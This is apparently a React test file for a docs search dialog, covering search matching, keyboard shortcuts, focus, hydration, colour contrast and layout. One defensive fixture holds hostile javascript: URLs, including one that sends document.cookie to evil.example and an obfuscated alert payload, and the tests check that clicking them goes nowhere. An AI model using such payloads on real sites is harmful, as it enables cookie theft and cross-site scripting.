import { act, cleanup, fireEvent, render, screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { hydrateRoot } from 'react-dom/client';
import { renderToString } from 'react-dom/server';
import { afterEach, describe, expect, it, vi } from 'vitest';

import { colourClasses, contrast, iconsBelow, outlinesBelow, textBelow, themeColourClasses } from '../../lib/docs/colour-check';
import { DocsRouterProvider } from './docs-router';
import { DocsSearch, docsSearchFilter } from './docs-search';
import type { DocsSearchPage } from './docs-search';

afterEach(() => {
    vi.unstubAllGlobals();
    vi.restoreAllMocks();
});

const pages: DocsSearchPage[] = [
    {
        title: 'Gates',
        group: 'Write a flow',
        url: '/docs/0.x/gates',
        headings: [
            { title: 'Add a gate to a stage', url: '/docs/0.x/gates#add-a-gate-to-a-stage' },
            { title: 'Answer a gate in your own terminal', url: '/docs/0.x/gates#answer-a-gate-in-your-own-terminal' },
        ],
    },
    {
        title: 'Runs',
        group: 'Run work',
        url: '/docs/0.x/runs',
        headings: [
            { title: 'Start a run', url: '/docs/0.x/runs#start-a-run' },
            { title: 'Change a flow during a run', url: '/docs/0.x/runs#change-a-flow-during-a-run' },
        ],
    },
    {
        title: 'Flows and stages',
        group: 'Write a flow',
        url: '/docs/0.x/flows-and-stages',
        headings: [
            {
                title: 'Errors fail the check, warnings do not',
                url: '/docs/0.x/flows-and-stages#errors-fail-the-check-warnings-do-not',
            },
            { title: 'Check a flow', url: '/docs/0.x/flows-and-stages#check-a-flow' },
        ],
    },
    {
        title: 'Configuration',
        group: 'Reference',
        url: '/docs/0.x/configuration',
        headings: [{ title: 'Settings and their defaults', url: '/docs/0.x/configuration#settings-and-their-defaults' }],
    },
];

/**
 * Draws the search with a router whose navigate is the returned mock, and
 * opens it. `search` puts a query in the box in one go, as a paste does.
 */
async function openSearch() {
    const navigate = vi.fn();
    const user = userEvent.setup();

    render(
        <DocsRouterProvider navigate={navigate}>
            <DocsSearch pages={pages} version="0.x" />
        </DocsRouterProvider>,
    );

    await user.click(screen.getByRole('button', { name: /Search docs/ }));

    const input = screen.getByPlaceholderText('Search the 0.x docs…');
    const search = async (query: string) => {
        await user.clear(input);
        await user.paste(query);
    };

    return { navigate, user, search };
}

/** The titles of the results shown, in their order. */
const results = () =>
    within(screen.getByRole('dialog'))
        .queryAllByRole('option')
        .map((option) => option.querySelector('span')?.textContent);

describe('DocsSearch', () => {
    it('opens from its button, with every page and heading', async () => {
        await openSearch();

        expect(screen.getByRole('dialog', { name: 'Search the docs' })).toBeInTheDocument();
        expect(screen.getByText('Search page titles and headings in version 0.x')).toBeInTheDocument();
        expect(results()).toHaveLength(11);
    });

    it('opens and closes on ⌘K and Ctrl+K, unless it does not listen', () => {
        const { rerender } = render(<DocsSearch pages={pages} version="0.x" />);

        act(() => {
            fireEvent.keyDown(window, { key: 'k', metaKey: true });
        });
        expect(screen.getByRole('dialog')).toBeInTheDocument();

        act(() => {
            fireEvent.keyDown(window, { key: 'K', ctrlKey: true });
        });
        expect(screen.queryByRole('dialog')).toBeNull();

        rerender(<DocsSearch pages={pages} version="0.x" listen={false} />);
        act(() => {
            fireEvent.keyDown(window, { key: 'k', metaKey: true });
        });
        expect(screen.queryByRole('dialog')).toBeNull();
    });

    it('finds the pages and headings with every word typed, in any order', async () => {
        const { search } = await openSearch();

        await search('gate');
        expect(results()).toEqual(['Gates', 'Add a gate to a stage', 'Answer a gate in your own terminal']);

        await search('run flow');
        expect(results()).toEqual(['Change a flow during a run']);
    });

    it("finds a page by its group, but not the page's headings", async () => {
        const { search } = await openSearch();

        await search('reference');

        expect(results()).toEqual(['Configuration']);
    });

    it('ranks the titles that start with what is typed first', async () => {
        const { search } = await openSearch();

        await search('check');

        expect(results()).toEqual(['Check a flow', 'Errors fail the check, warnings do not']);
    });

    it('says when nothing matches', async () => {
        const { search } = await openSearch();

        await search('webhook');

        expect(results()).toEqual([]);
        expect(screen.getByText('No pages or headings match.')).toBeInTheDocument();
    });

    it("goes to a heading's URL through the router, and closes", async () => {
        const { navigate, user, search } = await openSearch();

        await search('start a run');
        await user.click(screen.getByRole('option', { name: 'Start a run' }));

        expect(navigate.mock.calls).toEqual([['/docs/0.x/runs#start-a-run']]);
        expect(screen.queryByRole('dialog')).toBeNull();
    });

    it("goes to the first result's page on Enter", async () => {
        const { navigate, user, search } = await openSearch();

        await search('configuration');
        await user.keyboard('{Enter}');

        expect(navigate.mock.calls).toEqual([['/docs/0.x/configuration']]);
    });
});

/** Presses ⌘K on the page. */
const commandK = () =>
    act(() => {
        fireEvent.keyDown(window, { key: 'k', metaKey: true });
    });

/** The search's own button, found while a dialog hides the rest of the page from screen readers too. */
const searchButton = () => screen.getAllByRole('button', { name: /Search docs/, hidden: true })[0]!;

describe('focus', () => {
    it('says its button opens a dialog, and gives focus back to it after Escape', async () => {
        const user = userEvent.setup();

        render(<DocsSearch pages={pages} version="0.x" />);

        const button = searchButton();

        expect(button).toHaveAttribute('aria-haspopup', 'dialog');
        expect(button).toHaveAttribute('aria-expanded', 'false');

        await user.click(button);
        expect(button).toHaveAttribute('aria-expanded', 'true');

        await user.keyboard('{Escape}');

        expect(screen.queryByRole('dialog')).toBeNull();
        expect(button).toHaveFocus();
    });

    it('gives focus to its button after Escape when ⌘K opened it', async () => {
        const user = userEvent.setup();

        render(<DocsSearch pages={pages} version="0.x" />);
        commandK();
        await user.keyboard('{Escape}');

        expect(searchButton()).toHaveFocus();
    });
});

describe('keys', () => {
    it('ignores a keydown with no key, such as the one autofill sends', () => {
        const errors: unknown[] = [];
        const onError = (event: ErrorEvent) => {
            errors.push(event.error);
            event.preventDefault();
        };

        render(<DocsSearch pages={pages} version="0.x" />);
        window.addEventListener('error', onError);

        try {
            act(() => {
                window.dispatchEvent(new Event('keydown'));
            });
        } finally {
            window.removeEventListener('error', onError);
        }

        expect(errors).toEqual([]);
        expect(screen.queryByRole('dialog')).toBeNull();
    });

    it('shows ⌘K on a Mac and Ctrl K elsewhere, and names both keys for screen readers', () => {
        const platform = vi.spyOn(navigator, 'platform', 'get').mockReturnValue('Win32');

        render(<DocsSearch pages={pages} version="0.x" />);

        expect(searchButton()).toHaveAttribute('aria-keyshortcuts', 'Meta+K Control+K');
        expect(within(searchButton()).getByText('Ctrl K')).toBeInTheDocument();

        cleanup();
        platform.mockReturnValue('MacIntel');
        render(<DocsSearch pages={pages} version="0.x" />);

        expect(within(searchButton()).getByText('⌘K')).toBeInTheDocument();
    });
});

describe('several copies on a page', () => {
    it('opens one dialog on ⌘K, however many copies listen, and closes it on the next', () => {
        render(
            <>
                <DocsSearch pages={pages} version="0.x" />
                <DocsSearch pages={pages} version="0.x" />
            </>,
        );

        commandK();
        expect(document.querySelectorAll('[role="dialog"]')).toHaveLength(1);

        commandK();
        expect(document.querySelectorAll('[role="dialog"]')).toHaveLength(0);
    });

    it('opens the copy whose button is on screen, as when CSS hides a mobile copy', async () => {
        const user = userEvent.setup();

        render(
            <>
                <DocsSearch pages={pages} version="hidden" />
                <DocsSearch pages={pages} version="shown" />
            </>,
        );

        const [hidden, shown] = screen.getAllByRole('button', { name: /Search docs/ });

        // jsdom lays nothing out, so no button has a box; give the shown one a box, as a browser would.
        shown!.getClientRects = () => [new DOMRect(0, 0, 200, 40)] as unknown as DOMRectList;

        commandK();

        expect(document.querySelectorAll('[role="dialog"]')).toHaveLength(1);
        expect(screen.getByRole('dialog')).toHaveAccessibleDescription('Search page titles and headings in version shown');

        await user.keyboard('{Escape}');
        expect(shown).toHaveFocus();
        expect(hidden).not.toHaveFocus();
    });
});

describe('the server render', () => {
    it("renders ⌘K, then the reader's own keys once hydrated, without a mismatch", async () => {
        vi.spyOn(navigator, 'platform', 'get').mockReturnValue('Win32');

        const host = document.createElement('div');
        const errors = vi.spyOn(console, 'error').mockImplementation(() => {});
        const recoverable = vi.fn();

        host.innerHTML = renderToString(<DocsSearch pages={pages} version="0.x" />);
        document.body.append(host);

        expect(host).toHaveTextContent('⌘K');

        try {
            const root = await act(async () => hydrateRoot(host, <DocsSearch pages={pages} version="0.x" />, { onRecoverableError: recoverable }));

            expect(host).toHaveTextContent('Ctrl K');
            expect(recoverable).not.toHaveBeenCalled();
            expect(errors).not.toHaveBeenCalled();

            act(() => root.unmount());
        } finally {
            host.remove();
        }
    });
});

describe('the colours', () => {
    /** Draws the search, and opens it with a query that selects a result. */
    async function drawn() {
        const user = userEvent.setup();
        const { container } = render(<DocsSearch pages={pages} version="0.x" />);
        const closed = { theme: themeColourClasses(container), below: [...textBelow(container), ...iconsBelow(container), ...outlinesBelow(container)] };

        await user.click(searchButton());
        await user.paste('gate');

        return { closed, dialog: screen.getByRole('dialog') };
    }

    it('draws the button and the dialog in the docs colours, which .dark leaves light', async () => {
        const { closed, dialog } = await drawn();

        expect(closed.theme).toEqual([]);
        expect(themeColourClasses(dialog)).toEqual([]);
    });

    it('keeps text and the placeholder at 4.5:1, icons at 3:1, and one solid accent outline on what has focus or is picked', async () => {
        const { closed, dialog } = await drawn();

        expect(closed.below).toEqual([]);
        expect(within(dialog).getAllByRole('option').some((option) => option.getAttribute('aria-selected') === 'true')).toBe(true);
        expect([...textBelow(dialog), ...iconsBelow(dialog), ...outlinesBelow(dialog)]).toEqual([]);

        const placeholder = colourClasses(within(dialog).getByRole('combobox').className, 'text').filter((paint) => paint.variants.includes('placeholder'));

        expect(placeholder).toHaveLength(1);
        expect(contrast(placeholder[0]!, '#ffffff')).toBeGreaterThanOrEqual(4.5);
    });

    it('keeps the article styles off its button and its key hint', () => {
        render(<DocsSearch pages={pages} version="0.x" />);

        expect(searchButton().closest('.not-prose')).not.toBeNull();
    });
});

describe('the layout', () => {
    it('puts the close button in the row of the search box, so the two line up', async () => {
        await openSearch();

        const dialog = screen.getByRole('dialog');
        const close = within(dialog).getByRole('button', { name: 'Close' });
        const box = within(dialog).getByRole('combobox');

        expect(close.parentElement).toBe(box.parentElement);
        expect(close.parentElement).toHaveClass('flex', 'items-center');
    });

    it("draws the search box's focus inside its edge, as the dialog clips what is outside it", async () => {
        await openSearch();

        const box = within(screen.getByRole('dialog')).getByRole('combobox');

        expect(box).toHaveClass('focus-visible:-outline-offset-2');
        expect(box).not.toHaveClass('focus-visible:outline-offset-2');
    });

    it('keeps the typed text off the inside of the focus outline', async () => {
        await openSearch();

        expect(within(screen.getByRole('dialog')).getByRole('combobox')).toHaveClass('px-2');
    });

    it('ends the result list above the bottom edge of the dialog, so a result cut by scrolling is not cut flush at the edge', async () => {
        await openSearch();

        const list = within(screen.getByRole('dialog')).getByRole('listbox');

        // Below the list, not in it: padding inside a list that scrolls scrolls with its results.
        expect(list).not.toHaveClass('pb-2');
        expect(list.parentElement).toHaveClass('pb-2');
    });
});

describe('a result whose URL is not a web page', () => {
    const hostile: DocsSearchPage[] = [
        {
            title: 'Gates',
            group: 'Write a flow',
            url: "javascript:fetch('//evil.example/?'+document.cookie)",
            headings: [{ title: 'Add a gate to a stage', url: ' java\nscript:alert(document.domain)' }],
        },
    ];

    it("goes nowhere through the host's router", async () => {
        const navigate = vi.fn();
        const user = userEvent.setup();

        render(
            <DocsRouterProvider navigate={navigate}>
                <DocsSearch pages={hostile} version="0.x" />
            </DocsRouterProvider>,
        );
        await user.click(searchButton());
        await user.click(screen.getByRole('option', { name: /^Gates/ }));
        await user.click(searchButton());
        await user.click(screen.getByRole('option', { name: 'Add a gate to a stage' }));

        expect(navigate).not.toHaveBeenCalled();
    });

    it('goes nowhere without a router, where navigating loads the page', async () => {
        const assign = vi.fn();
        const user = userEvent.setup();

        vi.stubGlobal('location', { href: 'https://docs.example.com/docs/0.x/gates', assign });
        render(<DocsSearch pages={hostile} version="0.x" />);
        await user.click(searchButton());
        await user.click(screen.getByRole('option', { name: /^Gates/ }));

        expect(assign).not.toHaveBeenCalled();
    });
});

describe('docsSearchFilter', () => {
    it('reads a long, hostile query in linear time', () => {
        const words = Array.from({ length: 20_000 }, (_, n) => `w${n}`);
        // Every word is in the title, but only after a long run that each search has to cross.
        const title = `${'w'.repeat(100_000)} ${words.join(' ')}`;
        const query = `${words.join(' ')} missing`;
        const started = performance.now();

        docsSearchFilter('', query, [title]);

        // Reading every word of this query took minutes; a busy machine reads its first 200 characters well inside this.
        expect(performance.now() - started).toBeLessThan(5_000);
    });

    it('still matches every word of an ordinary query, in any order', () => {
        expect(docsSearchFilter('', 'flow run', ['Change a flow during a run'])).toBeGreaterThan(0);
        expect(docsSearchFilter('', 'flow webhook', ['Change a flow during a run'])).toBe(0);
        expect(docsSearchFilter('', 'change', ['Change a flow during a run'])).toBe(1);
        expect(docsSearchFilter('', '', ['Change a flow during a run'])).toBe(1);
    });
});
